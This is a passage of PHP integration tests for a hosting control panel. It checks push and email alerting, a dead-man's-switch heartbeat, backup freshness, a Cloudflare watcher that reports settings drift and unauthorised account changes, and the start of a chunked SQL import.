        $alerts->run($now);
        assert_same(3, count($calls), json_encode(array_column($calls, 'url')));
        assert_true(!in_array('https://fcm.googleapis.com/fcm/send/customer', array_column($calls, 'url'), true), 'customers never get platform alerts');
        $m = $read($calls[0]);
        assert_same('Under Attack mode switched ON for push-attack.test', $m['title']);
        assert_same(["/dns/{$zone}#security", 'critical'], [$m['url'], $m['severity']]);
        assert_true(str_starts_with($m['body'], 'Requests jumped to 40,000 a minute.'), $m['body']);
        assert_same(['aes128gcm', 'high', '14400'], [$calls[0]['headers']['Content-Encoding'], $calls[0]['headers']['Urgency'], $calls[0]['headers']['TTL']]);
        assert_true(str_starts_with($calls[0]['headers']['Authorization'], 'vapid t=') && str_contains($calls[0]['headers']['Authorization'], 'k=' . C::b64u(C::publicRaw($vapid))));
        assert_true(!isset($calls[0]['headers']['Topic']), 'an event is never collapsed');
        assert_true(!str_contains($calls[0]['body'], 'push-attack'), 'the push service sees only ciphertext');
        $alerts->run($now + 60);
        assert_same(3, count($calls), 'once');

        // A warning: the laptop (warnings) and the other admin (everything), not the phone (critical only).
        $calls = [];
        $db->update('servers', ['disk_used_gb' => 95], 'id = 1');
        $alerts->run($now + 120);
        assert_same(['https://fcm.googleapis.com/fcm/send/laptop', 'https://updates.push.services.mozilla.com/wpush/v2/theirs'], array_column($calls, 'url'));
        assert_true(isset($calls[0]['headers']['Topic']) && strlen($calls[0]['headers']['Topic']) <= 32, 'a condition: newer news replaces undelivered');
        $tag = $read($calls[0])['tag'];
        // It clears: a quiet "Resolved" with the same tag, so it replaces the alert.
        $calls = [];
        $db->update('servers', ['disk_used_gb' => 10], 'id = 1');
        $alerts->run($now + 180);
        assert_same(2, count($calls));
        $r = $read($calls[0]);
        assert_true(str_starts_with($r['title'], 'Resolved: ') && $r['tag'] === $tag && $r['quiet'] === true, json_encode($r));
        assert_same('low', $calls[0]['headers']['Urgency']);

        // A sign-in to the admin's own account from somewhere new: their devices only, whatever their level.
        $calls = [];
        (new \ManageHost\Security\AccountNotices($db))->queue($admin, 'sign_in_country', 'New sign-in to your account from Germany', 'Chrome on Windows, 203.0.113.9.', '203.0.113.9', $now + 200);
        (new \ManageHost\Security\AccountNotices($db))->queue($customer, 'sign_in_country', 'Customer notice', 'x', null, $now + 200);
        $alerts->run($now + 240);
        assert_same(['https://web.push.apple.com/phone', 'https://fcm.googleapis.com/fcm/send/laptop'], array_column($calls, 'url'));
        assert_same('New sign-in to your account from Germany', $read($calls[0])['title']);

        // The phone uninstalled the app: Apple answers 410 and the subscription goes.
        $calls = [];
        $db->query('UPDATE push_subscriptions SET window_start = NULL, window_count = 0'); // the laptop has had its 4 this hour
        $answer = fn (string $url) => str_contains($url, 'apple.com') ? [410, 'Unregistered'] : [201, ''];
        $db->insert('attack_mode_events', ['zone_id' => $zone, 'action' => 'detected', 'message' => 'Errors and requests up.', 'created_at' => gmdate('Y-m-d H:i:s', $now + 280)]);
        $alerts->run($now + 300);
        assert_same(3, count($calls));
        assert_same(null, $db->scalar('SELECT id FROM push_subscriptions WHERE id = ?', [$phoneId]));
        // A service that errors is recorded on the device, and the run's delivery row says so.
        $answer = fn (string $url) => str_contains($url, 'mozilla') ? [500, 'oops'] : [201, ''];
        $db->insert('attack_mode_events', ['zone_id' => $zone, 'action' => 'off', 'message' => 'Quiet again.', 'created_at' => gmdate('Y-m-d H:i:s', $now + 330)]);
        $alerts->run($now + 360);
        assert_same('HTTP 500: oops', $db->scalar("SELECT last_error FROM push_subscriptions WHERE label = 'Linux · Firefox'"));
        assert_true(str_contains((string) $db->scalar("SELECT error FROM alert_deliveries WHERE channel = 'webpush' ORDER BY id DESC LIMIT 1"), 'Linux · Firefox: HTTP 500'));
        $answer = [201, ''];

        // A storm: more than three at once is one summary; past the hourly cap, nothing more until the hour is up.
        $calls = [];
        $db->query("UPDATE push_subscriptions SET window_start = NULL, window_count = 0");
        foreach (range(1, 6) as $i) {
            $db->insert('attack_mode_events', ['zone_id' => $zone, 'action' => 'detected', 'message' => "Wave {$i}", 'created_at' => gmdate('Y-m-d H:i:s', $now + 400)]);
        }
        $alerts->run($now + 420);
        $laptopCalls = array_values(array_filter($calls, fn ($c) => str_contains($c['url'], 'laptop')));
        assert_same(1, count($laptopCalls));
        $s = $read($laptopCalls[0]);
        assert_same(['6 new alerts · 6 critical', '/alerts'], [$s['title'], $s['url']]);
        $db->query("UPDATE push_subscriptions SET window_count = 4");
        $calls = [];
        $db->insert('attack_mode_events', ['zone_id' => $zone, 'action' => 'detected', 'message' => 'Wave 7', 'created_at' => gmdate('Y-m-d H:i:s', $now + 450)]);
        $alerts->run($now + 480);
        assert_same([], $calls, 'capped for the hour');

        // Switched off for the platform: nothing is sent, and nothing piles up for later.
        Config::set(Config::merge(Config::all(), ['alerts' => ['webpush' => false]]));
        $db->query("UPDATE push_subscriptions SET window_count = 0, window_start = NULL");
        $db->insert('attack_mode_events', ['zone_id' => $zone, 'action' => 'detected', 'message' => 'Wave 8', 'created_at' => gmdate('Y-m-d H:i:s', $now + 500)]);
        $alerts->run($now + 540);
        assert_same([], $calls);
        assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM alerts WHERE webpushed_at IS NULL'));

        // A test notification to one device.
        Config::set(Config::merge(Config::all(), ['alerts' => ['webpush' => true]]));
        $laptopId = (int) $db->scalar("SELECT id FROM push_subscriptions WHERE label = 'Mac · Chrome'");
        $push->test($laptopId);
        assert_same('Test: notifications reach this device', $read(end($calls))['title']);
        $answer = [403, 'Bad VAPID'];
        assert_throws(RuntimeException::class, fn () => $push->test($laptopId));
    } finally {
        \ManageHost\Alerts\Http::$fake = null;
        \ManageHost\Alerts\WebPush::$keySource = null;
        $db->query('DELETE FROM push_subscriptions');
        $db->query('DELETE FROM alerts');
        $db->query('DELETE FROM zones WHERE id = ?', [$zone]);
        $db->query('DELETE FROM users WHERE id IN (?, ?, ?)', [$admin, $other, $customer]);
        $db->update('servers', ['disk_used_gb' => 10], "status <> 'retired'");
        Config::set($control);
    }
});

test('integration: the dead-man\'s switch pings while alerts work and says what stops them; push alerts go out on a second channel', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, [
        'alerts' => ['from' => 'alerts@wildye.test', 'max_per_hour' => 12, 'deadman_url' => 'https://hc-ping.com/5d1e', 'push_url' => 'https://ntfy.sh/mh-itest', 'push_token' => 'tk_123'],
        'mail' => ['ghostparse' => ['api_key' => 'ek_live_test']],
        'hosting' => ['disk_percent' => 100, 'sites_per_server' => 1000],
        'backups' => ['enabled' => false],
    ]));
    $calls = [];
    $answer = [200, 'OK'];
    \ManageHost\Alerts\Http::$fake = function (string $url, string $body, array $headers) use (&$calls, &$answer): array {
        $calls[] = ['url' => $url, 'body' => $body, 'headers' => $headers];
        return $answer;
    };
    $mail = new FakeGhostParse();
    $alerts = new \ManageHost\Alerts\Alerts($db, $mail->transport());
    try {
        $db->query('DELETE FROM alerts');
        $db->query('DELETE FROM alert_deliveries');
        $db->query("UPDATE servers SET status = 'active', last_seen_at = UTC_TIMESTAMP(), disk_used_gb = 10, disk_total_gb = 100 WHERE status <> 'retired'");
        \ManageHost\Alerts\Alerts::workerAlive();
        $now = time();

        // All well: the success URL, every time it's asked.
        assert_true(\ManageHost\Alerts\Deadman::tick($db, $now) === true);
        assert_same('https://hc-ping.com/5d1e', $calls[0]['url']);
        assert_same(true, \ManageHost\Alerts\Deadman::state($db)['ok']);

        // The worker stops: healthchecks.io's failure URL, with the reason.
        touch(\ManageHost\Alerts\Alerts::aliveFile(), $now - 900);
        assert_true(\ManageHost\Alerts\Deadman::tick($db, $now) === false);
        assert_same('https://hc-ping.com/5d1e/fail', end($calls)['url']);
        assert_true(str_contains(end($calls)['body'], 'control worker has stopped'), end($calls)['body']);
        \ManageHost\Alerts\Alerts::workerAlive();
        // The control database stops answering: still pinged, from the heartbeat, as a failure.
        assert_true(\ManageHost\Alerts\Deadman::tick(null, $now, 'Connection refused') === false);
        assert_true(str_contains(end($calls)['body'], 'control database is not answering'), end($calls)['body']);
        // Another service without a failure URL: the ping is left out, so its check goes late.
        Config::set(Config::merge(Config::all(), ['alerts' => ['deadman_url' => 'https://heartbeat.example.test/abc']]));
        $n = count($calls);
        assert_true(\ManageHost\Alerts\Deadman::tick(null, $now, 'down') === false);
        assert_same($n, count($calls));
        Config::set(Config::merge(Config::all(), ['alerts' => ['deadman_url' => 'https://hc-ping.com/5d1e']]));

        // A critical alert: pushed (ntfy, urgent, with the token) as well as emailed; once.
        $calls = [];
        $db->update('servers', ['status' => 'offline', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now - 400)], 'id = 1');
        $alerts->run($now);
        assert_same(1, count($calls), json_encode($calls));
        assert_same('https://ntfy.sh/mh-itest', $calls[0]['url']);
        assert_true(str_starts_with($calls[0]['headers']['Title'], '[ManageHost] CRITICAL: '), $calls[0]['headers']['Title']);
        assert_same('urgent', $calls[0]['headers']['Priority']);
        assert_same('Bearer tk_123', $calls[0]['headers']['Authorization']);
        assert_true(str_contains($calls[0]['body'], 'is offline'));
        assert_same(1, count($mail->sent), 'email still goes');
        $alerts->run($now + 60);
        assert_same(1, count($calls), 'pushed once');
        // Its resolution follows.
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now + 120)], 'id = 1');
        $alerts->run($now + 120);
        assert_same(2, count($calls));
        assert_true(stripos($calls[1]['headers']['Title'], 'resolved') !== false && str_contains($calls[1]['body'], '[RESOLVED]'), $calls[1]['headers']['Title']);
        // Warnings stay off the push channel unless asked for.
        $db->update('servers', ['disk_used_gb' => 92], 'id = 1');
        $alerts->run($now + 180);
        assert_same(2, count($calls));
        $db->update('servers', ['disk_used_gb' => 10], 'id = 1');

        // Email failing for a quarter of an hour: an alert on the push channel, and the dead-man's switch fails.
        $mail->fail = [502, json_encode(['error' => 'send_failed', 'message' => 'Upstream down'])];
        $db->update('servers', ['status' => 'offline', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now)], 'id = 1');
        $alerts->run($now + 240);
        $alerts->run($now + 240 + 1000);
        $keys = array_column($db->all("SELECT alert_key FROM alerts WHERE status = 'open'"), 'alert_key');
        assert_true(in_array('alerts.email_failing', $keys, true), json_encode($keys));
        assert_true(str_contains(implode("\n", array_column($calls, 'body')), 'Alert emails are failing'));
        assert_true(\ManageHost\Alerts\Deadman::tick($db, $now + 1300) === false);
        assert_true(str_contains(end($calls)['body'], 'Alert emails have failed since'), end($calls)['body']);
        $mail->fail = null;

        // A push channel that refuses is recorded as such, and email is unaffected.
        $answer = [403, 'forbidden'];
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now + 1600)], 'id = 1');
        $alerts->run($now + 1600);
        assert_same('failed', $db->scalar("SELECT status FROM alert_deliveries WHERE channel = 'push' ORDER BY id DESC LIMIT 1"));
        assert_same('sent', $db->scalar("SELECT status FROM alert_deliveries WHERE channel = 'email' ORDER BY id DESC LIMIT 1"));

        // Formats from the URL.
        Config::set(Config::merge(Config::all(), ['alerts' => ['push_url' => 'https://hooks.slack.com/services/T/B/x']]));
        assert_same('slack', \ManageHost\Alerts\Push::format());
        Config::set(Config::merge(Config::all(), ['alerts' => ['push_url' => 'https://example.test/hook']]));
        assert_same('json', \ManageHost\Alerts\Push::format());
        assert_same('json · example.test', \ManageHost\Alerts\Push::where(), 'no secret path shown');
    } finally {
        \ManageHost\Alerts\Http::$fake = null;
        \ManageHost\Alerts\Alerts::workerAlive();
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s'), 'disk_used_gb' => 10], "status <> 'retired'");
        $db->query('DELETE FROM alerts');
        Config::set($control);
    }
});

test('integration: backups and binary log shipping that stop running raise alerts, not only ones that fail', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, ['backups' => ['enabled' => true, 'point_in_time' => true]]));
    try {
        $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
        $server = (new \ManageHost\Services\Placements($db))->primaryServerId((int) $site['id']);
        $fresh = new \ManageHost\Backup\Freshness($db);
        $now = time();
        $find = static function (array $late, string $domain): ?string {
            foreach ($late as $l) {
                foreach ($l['sites'] as $line) {
                    if (str_starts_with($line, "{$domain}:")) {
                        return $line;
                    }
                }
            }
            return null;
        };
        // Edge and email servers take no backup jobs, so they're never late for one.
        $edgeId = (int) $db->insert('servers', ['name' => 'edge-fresh-1', 'role' => 'node', 'kind' => 'edge', 'status' => 'active', 'public_ipv4' => '198.51.100.98', 'created_at' => gmdate('Y-m-d H:i:s', $now - 5 * 86400)]);
        $mailId = (int) $db->insert('servers', ['name' => 'mail-fresh-1', 'role' => 'node', 'kind' => 'email', 'status' => 'active', 'public_ipv4' => '198.51.100.97', 'created_at' => gmdate('Y-m-d H:i:s', $now - 5 * 86400)]);
        $late = $fresh->late($now + 2 * 86400);
        $db->query('DELETE FROM servers WHERE id IN (?, ?)', [$edgeId, $mailId]);
        assert_true(!isset($late[$edgeId]) && !isset($late[$mailId]), 'no backup alert for edge or email servers');
        // Two days on with no backup: late, under the server that should make it.
        $db->update('sites', ['backup_frequency' => 'daily'], 'id = ?', [$site['id']]);
        $later = $now + 2 * 86400;
        $late = $fresh->late($later);
        assert_true($find($late, 'bob-app.test') !== null, json_encode($late));
        assert_true(isset($late[$server]) && $find([$late[$server]], 'bob-app.test') !== null);
        assert_true($late[$server]['own'] !== null, 'the server\'s own backup too');
        // A full backup a day before: on time.
        $at = gmdate('Y-m-d H:i:s', $later - 86400);
        $b = $db->insert('backups', ['site_id' => $site['id'], 'server_id' => $server, 'kind' => 'site', 'scope' => 'full', 'label' => 'bob-app.test', 'status' => 'done', 'trigger_type' => 'schedule', 'started_at' => $at, 'finished_at' => $at]);
        $s = $db->insert('backups', ['site_id' => null, 'server_id' => $server, 'kind' => 'server', 'scope' => 'full', 'label' => 'server', 'status' => 'done', 'trigger_type' => 'schedule', 'started_at' => $at, 'finished_at' => $at]);
        $late = $fresh->late($later);
        assert_same(null, $find($late, 'bob-app.test'));
        assert_true(!isset($late[$server]) || $late[$server]['own'] === null);
        // Frequent backups: the databases every few hours as well.
        $db->update('sites', ['backup_frequency' => 'frequent'], 'id = ?', [$site['id']]);
        $hasDb = (bool) $db->scalar("SELECT 1 FROM `databases` WHERE site_id = ? AND status = 'active' LIMIT 1", [$site['id']]);
        $line = (string) $find($fresh->late($later), 'bob-app.test');
        assert_true(str_contains($line, 'no full backup since'), 'a day is too long with frequent backups: ' . $line);
        $db->update('backups', ['finished_at' => gmdate('Y-m-d H:i:s', $later - 4 * 3600)], 'id = ?', [$b]);
        $line = $find($fresh->late($later), 'bob-app.test');
        assert_same($hasDb, $line !== null && str_contains($line, 'no database backup since'), (string) $line);
        // Failed backups don't count as backups.
        $db->update('backups', ['finished_at' => gmdate('Y-m-d H:i:s', $later - 600), 'status' => 'failed'], 'id = ?', [$b]);
        assert_true($find($fresh->late($later), 'bob-app.test') !== null);
        // Backups off: nothing is late.
        Config::set(Config::merge(Config::all(), ['backups' => ['enabled' => false]]));
        assert_same([], $fresh->late($later));
        assert_same([], $fresh->binlogs($later));
        Config::set(Config::merge(Config::all(), ['backups' => ['enabled' => true]]));

        // The binary log: a round within 20 minutes on a server with databases; errors are a warning.
        $planted = null;
        if (!$db->scalar("SELECT 1 FROM `databases` WHERE status = 'active' LIMIT 1")) {
            $planted = $db->insert('databases', ['user_id' => $site['user_id'], 'site_id' => $site['id'], 'server_id' => 1, 'name' => 'u_fresh', 'db_user' => 'u_fresh', 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
        }
        $dbServer = (int) $db->scalar("SELECT server_id FROM `databases` WHERE status = 'active' ORDER BY id LIMIT 1");
        $db->update('servers', ['binlog_round_at' => gmdate('Y-m-d H:i:s', $now - 60), 'binlog_errors' => null], 'id = ?', [$dbServer]);
        assert_same([], array_values(array_filter($fresh->binlogs($now), static fn ($x) => $x['id'] === $dbServer)));
        $db->update('servers', ['binlog_round_at' => gmdate('Y-m-d H:i:s', $now - 1800)], 'id = ?', [$dbServer]);
        $stopped = array_values(array_filter($fresh->binlogs($now), static fn ($x) => $x['id'] === $dbServer));
        assert_true($stopped !== [] && $stopped[0]['stopped'] !== null);
        $alerts = new \ManageHost\Alerts\Alerts($db);
        $conditions = array_column($alerts->conditions($now), null, 'key');
        assert_same('critical', $conditions["backup.binlog:{$dbServer}"]['severity'] ?? null);
        assert_true(str_contains($conditions["backup.binlog:{$dbServer}"]['detail'], 'managehost-binlog.timer'));
        $db->update('servers', ['binlog_round_at' => gmdate('Y-m-d H:i:s', $now - 60), 'binlog_errors' => 'shop: key not ready'], 'id = ?', [$dbServer]);
        $conditions = array_column($alerts->conditions($now), null, 'key');
        assert_same('warning', $conditions["backup.binlog:{$dbServer}"]['severity'] ?? null);
        // And late backups are an alert per server.
        $conditions = array_column($alerts->conditions($later), null, 'key');
        assert_true(isset($conditions["backup.late:{$server}"]) && str_contains($conditions["backup.late:{$server}"]['detail'], 'bob-app.test'), json_encode(array_keys($conditions)));
        $db->query('DELETE FROM backups WHERE id IN (?, ?)', [$b, $s]);
        if ($planted !== null) {
            $db->query('DELETE FROM `databases` WHERE id = ?', [$planted]);
        }
    } finally {
        $db->update('sites', ['backup_frequency' => 'daily'], "domain = 'bob-app.test'");
        $db->query('UPDATE servers SET binlog_round_at = UTC_TIMESTAMP(), binlog_errors = NULL');
        Config::set($control);
    }
});

test('integration: the Cloudflare watch reports settings that drifted, records that bypass the proxy, and account changes not made by the panel', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, ['cloudflare' => ['api_token' => 'test-token', 'account_id' => 'acct', 'watch' => true, 'watch_ignore_ips' => ['198.51.100.0/24']]]));
    $cf = Itest::$cf;
    \ManageHost\Security\CloudflareWatch::$trace = static fn (): string => '203.0.113.50';
    $savedServer = $db->first('SELECT public_ipv4, public_ipv6 FROM servers WHERE id = 1');
    try {
        $db->query("DELETE FROM platform_watch WHERE name = 'cloudflare'");
        $db->update('servers', ['public_ipv4' => '192.0.2.10'], 'id = 1');
        $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
        $zone = $db->first('SELECT * FROM zones WHERE id = ?', [$site['zone_id']]);
        $zid = (string) $zone['cf_zone_id'];
        $watch = new \ManageHost\Security\CloudflareWatch($db, $cf->client());
        $keys = static fn (array $p) => array_column($p, 'severity', 'key');

        // As the panel left it: nothing to say.
        $db->update('zones', ['managed_settings' => 1, 'aop_enabled' => 1, 'tls13_at' => gmdate('Y-m-d H:i:s')], 'id = ?', [$zone['id']]);
        $cf->settings[$zid] = ['ssl' => 'strict', 'always_use_https' => 'on', 'min_tls_version' => '1.2', 'tls_1_3' => 'on'] + ($cf->settings[$zid] ?? []);
        $cf->originPulls[$zid] = true;
        foreach ($cf->records[$zid] ?? [] as $rid => $r) {
            $cf->records[$zid][$rid]['proxied'] = true;
        }
        assert_same([], $watch->drift(), json_encode($watch->drift()));

        // Someone loosens SSL and turns origin pulls off: critical.
        $cf->settings[$zid]['ssl'] = 'flexible';
        $cf->originPulls[$zid] = false;
        $problems = $watch->drift();
        assert_same('critical', $keys($problems)["cloudflare.drift:{$zone['id']}"] ?? null);
        assert_true(str_contains($problems[0]['detail'], 'SSL is "flexible"') && str_contains($problems[0]['detail'], 'Authenticated Origin Pulls is off'), $problems[0]['detail']);
        // Full (not strict) and HTTPS off alone: a warning.
        $cf->settings[$zid]['ssl'] = 'full';
        $cf->settings[$zid]['always_use_https'] = 'off';
        $cf->originPulls[$zid] = true;
        assert_same('warning', $keys($watch->drift())["cloudflare.drift:{$zone['id']}"] ?? null);
        // A zone whose settings the customer keeps (not managed) isn't held to them.
        $db->update('zones', ['managed_settings' => 0], 'id = ?', [$zone['id']]);
        assert_same([], $watch->drift());
        $db->update('zones', ['managed_settings' => 1], 'id = ?', [$zone['id']]);
        $cf->settings[$zid]['ssl'] = 'strict';
        $cf->settings[$zid]['always_use_https'] = 'on';

        // A record pointing at one of our servers with the proxy off.
        $cf->records[$zid]['leak'] = ['id' => 'leak', 'type' => 'A', 'name' => 'direct.bob-app.test', 'content' => '192.0.2.10', 'proxied' => false];
        $cf->records[$zid]['mail'] = ['id' => 'mail', 'type' => 'A', 'name' => 'mail.bob-app.test', 'content' => '198.51.100.25', 'proxied' => false];
        // A WILDYE edge running the agent is a server too, but a site on the edges points at it unproxied by design.
        $edgeServer = (int) $db->insert('servers', ['name' => 'edge-lon-9', 'role' => 'node', 'kind' => 'edge', 'status' => 'active', 'public_ipv4' => '198.51.100.99', 'created_at' => gmdate('Y-m-d H:i:s')]);
        $cf->records[$zid]['edge'] = ['id' => 'edge', 'type' => 'A', 'name' => 'bob-app.test', 'content' => '198.51.100.99', 'proxied' => false];
        $problems = $watch->drift();
        $db->query('DELETE FROM servers WHERE id = ?', [$edgeServer]);
        unset($cf->records[$zid]['edge']);
        assert_true(!str_contains($problems[0]['detail'] ?? '', 'edge-lon-9'), 'edge addresses are not exposed origins: ' . ($problems[0]['detail'] ?? ''));
        assert_same(['cloudflare.exposed:' . $zone['id'] => 'critical'], $keys($problems));
        assert_true(str_contains($problems[0]['detail'], 'direct.bob-app.test') && !str_contains($problems[0]['detail'], 'mail.bob-app.test'), 'only our servers: ' . $problems[0]['detail']);
        // The alert reads what the last check found.
        $conditions = array_column((new \ManageHost\Alerts\Alerts($db))->conditions(time()), null, 'key');
        assert_same('critical', $conditions['cloudflare.exposed:' . $zone['id']]['severity'] ?? null);
        unset($cf->records[$zid]['leak'], $cf->records[$zid]['mail']);
        $watch->drift();

        // The audit log: the first run only notes where it starts.
        $before = (int) $db->scalar('SELECT COALESCE(MAX(id), 0) FROM security_events');
        $t = time();
        $iso = static fn (int $at) => gmdate('Y-m-d\TH:i:s\Z', $at);
        $cf->auditLog = [['id' => 'old-1', 'when' => $iso($t - 3600), 'action' => ['type' => 'add', 'result' => true], 'actor' => ['email' => 'mallory@evil.test', 'ip' => '203.0.113.99', 'type' => 'user'], 'resource' => ['type' => 'account.member', 'id' => 'm1']]];
        assert_same(0, $watch->audit($t));
        // Then: the panel's own calls (by its address, learned from Cloudflare), Cloudflare itself and the office are ignored;
        // a stranger adding a member and an API token is critical; a sign-in alone is a warning.
        $cf->auditLog = [
            ['id' => 'a1', 'when' => $iso($t + 10), 'action' => ['type' => 'update', 'result' => true], 'actor' => ['email' => 'ops@wildye.test', 'ip' => '203.0.113.50', 'type' => 'user'], 'resource' => ['type' => 'zone.dns_record', 'id' => 'r1']],
            ['id' => 'a2', 'when' => $iso($t + 20), 'action' => ['type' => 'update', 'result' => true], 'actor' => ['type' => 'Cloudflare'], 'resource' => ['type' => 'zone.settings']],
            ['id' => 'a3', 'when' => $iso($t + 30), 'action' => ['type' => 'login', 'result' => true], 'actor' => ['email' => 'ops@wildye.test', 'ip' => '198.51.100.7', 'type' => 'user'], 'resource' => ['type' => 'user']],
            ['id' => 'a4', 'when' => $iso($t + 40), 'action' => ['type' => 'login', 'result' => true], 'actor' => ['email' => 'mallory@evil.test', 'ip' => '203.0.113.99', 'type' => 'user'], 'resource' => ['type' => 'user']],
            ['id' => 'a5', 'when' => $iso($t + 50), 'action' => ['type' => 'add', 'result' => true], 'actor' => ['email' => 'mallory@evil.test', 'ip' => '203.0.113.99', 'type' => 'user'], 'resource' => ['type' => 'account.member', 'id' => 'm2']],
            ['id' => 'a6', 'when' => $iso($t + 60), 'action' => ['type' => 'create', 'result' => true], 'actor' => ['email' => 'mallory@evil.test', 'ip' => '203.0.113.99', 'type' => 'user'], 'resource' => ['type' => 'api_token', 'id' => 't1']],
            ['id' => 'a7', 'when' => $iso($t + 70), 'action' => ['type' => 'login', 'result' => true], 'actor' => ['email' => 'ann@wildye.test', 'ip' => '192.0.2.99', 'type' => 'user'], 'resource' => ['type' => 'user']],
        ];
        assert_same(2, $watch->audit($t + 300));
        $events = $db->all('SELECT * FROM security_events WHERE id > ? ORDER BY id', [$before]);
        assert_same(2, count($events), json_encode($events));
        assert_same('cloudflare_change', $events[0]['kind']);
        assert_same('critical', $events[0]['severity']);
        assert_same('Cloudflare: 2 changes and 1 sign-in by mallory@evil.test from 203.0.113.99, not through the panel', $events[0]['summary']);
        assert_true(str_contains($events[0]['detail'], 'add account.member') && str_contains($events[0]['detail'], 'create api_token'), $events[0]['detail']);
        assert_same('203.0.113.99', $events[0]['client_ip']);
        assert_same('warning', $events[1]['severity'], 'a sign-in alone');
        // Read once: the next run has nothing new, and a later entry is picked up.
        assert_same(0, $watch->audit($t + 600));
        $cf->auditLog[] = ['id' => 'a8', 'when' => $iso($t + 700), 'action' => ['type' => 'create', 'result' => true], 'actor' => ['email' => 'mallory@evil.test', 'ip' => '203.0.113.99', 'type' => 'user'], 'resource' => ['type' => 'worker.script', 'id' => 'w1']];
        assert_same(1, $watch->audit($t + 900));
        assert_same('critical', $db->scalar('SELECT severity FROM security_events ORDER BY id DESC LIMIT 1'), 'a Worker can rewrite every page');

        // fail2ban on another server (GhostParse's) lifting and adding IP blocks with the account's token: one warning a day,
        // however many batches; anything more from that address is reported as usual.
        $ban = static fn (string $id, int $at, string $type) => ['id' => $id, 'when' => $iso($at), 'action' => ['type' => $type, 'result' => true], 'actor' => ['email' => 'derek@wildye.test', 'ip' => '2a03:2800:500::52f', 'type' => 'user'], 'resource' => ['type' => 'firewallaccessrules', 'id' => $id]];
        $cf->auditLog[] = $ban('b1', $t + 1000, 'firewallaccessrulesapi_delete');
        $cf->auditLog[] = $ban('b2', $t + 1010, 'firewallaccessrulesapi_create');
        assert_same(1, $watch->audit($t + 1100));
        $e = $db->first('SELECT * FROM security_events ORDER BY id DESC LIMIT 1');
        assert_same('warning', $e['severity']);
        assert_same('Cloudflare: addresses blocked or unblocked by derek@wildye.test from 2a03:2800:500::52f, not through the panel', $e['summary']);
        assert_true(str_contains($e['detail'], 'watch_ignore_ips'), $e['detail']);
        $cf->auditLog[] = $ban('b3', $t + 1200, 'firewallaccessrulesapi_delete');
        $cf->auditLog[] = array_replace($ban('b4', $t + 1210, 'firewallaccessrulesapi_delete'), ['actor' => ['email' => 'derek@wildye.test', 'ip' => '2a03:2800:500::9', 'type' => 'user']]);
        assert_same(0, $watch->audit($t + 1300), 'the same day, the same /64: already said');
        $cf->auditLog[] = array_replace($ban('b5', $t + 1400, 'create'), ['resource' => ['type' => 'api_token', 'id' => 't9']]);
        assert_same(1, $watch->audit($t + 1500));
        assert_same('critical', $db->scalar('SELECT severity FROM security_events ORDER BY id DESC LIMIT 1'), 'a new token from there is not routine');
        // A server of ours calls from another address in its /64: ours.
        $db->update('servers', ['public_ipv6' => '2001:db8:77::1'], 'id = 1');
        $cf->auditLog[] = array_replace($ban('b6', $t + 1600, 'update'), ['actor' => ['email' => 'derek@wildye.test', 'ip' => '2001:db8:77::abcd', 'type' => 'user'], 'resource' => ['type' => 'zone.dns_record', 'id' => 'r9']]);
        assert_same(0, $watch->audit($t + 1700));
        $db->update('servers', ['public_ipv6' => $savedServer['public_ipv6']], 'id = 1');
        assert_same('2001:db8:77::/64', \ManageHost\Security\CloudflareWatch::network('2001:db8:77::abcd'));
        assert_same('203.0.113.9', \ManageHost\Security\CloudflareWatch::network('203.0.113.9'));

        // A token without the permission: said so, nothing raised.
        $cf->auditStatus = 403;
        assert_same(0, $watch->audit($t + 1200));
        assert_true(str_contains((string) \ManageHost\Alerts\WatchState::get($db, 'cloudflare')['audit_error'], 'Account Settings : Read'));
        $cf->auditStatus = null;
    } finally {
        \ManageHost\Security\CloudflareWatch::$trace = null;
        $cf->auditLog = [];
        $db->update('servers', ['public_ipv4' => $savedServer['public_ipv4'], 'public_ipv6' => $savedServer['public_ipv6']], 'id = 1');
        $db->query("DELETE FROM platform_watch WHERE name = 'cloudflare'");
        Config::set($control);
    }
});

test('integration: a SQL file uploaded in pieces is imported into one database only, safely, with progress', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, ['paths' => ['imports' => '/srv/mh-test/imports']]));
    try {
        $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
        $bob = $db->first("SELECT * FROM users WHERE id = ?", [$site['user_id']]);
        $svc = new DatabaseService($db, Itest::$queue);
        [$dbId, $name, $dbUser] = $svc->create($bob, 'imp', (int) $site['id'], (int) Itest::$admin['id']);
        assert_same('done', Itest::work()['status']);
        $database = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        $imports = new \ManageHost\Services\ImportService($db, Itest::$queue);
        $upload = function (string $content, string $filename, bool $drop = false) use ($imports, $database, $db): array {
            $start = $imports->start($database, $filename, strlen($content), $drop, (int) Itest::$admin['id']);
            $import = fn () => $db->first('SELECT * FROM db_imports WHERE id = ?', [$start['id']]);
            $offset = 0;
            $pieces = 0;
            while ($offset < strlen($content)) {
                $body = fopen('php://memory', 'w+b');
                fwrite($body, substr($content, $offset, \ManageHost\Services\ImportService::CHUNK));
                rewind($body);
                $offset = $imports->chunk($import(), $offset, $body);
                $pieces++;
            }
            $imports->complete($import(), (int) Itest::$admin['id']);
            $job = Itest::work();
            return [$import(), $job, $pieces];
        };

        // A mysqldump-style file: another database's name, replication lines, definers, a view, a trigger, a procedure.
        $inserts = '';
        for ($batch = 0; $batch < 300; $batch++) {
            $values = [];
            for ($i = $batch * 1000 + 1; $i <= ($batch + 1) * 1000; $i++) {
                $values[] = "({$i},'post number {$i}','" . str_repeat('lorem ', 4) . "')";
            }
            $inserts .= 'INSERT INTO `posts` VALUES ' . implode(",\n", $values) . ";\n";
        }
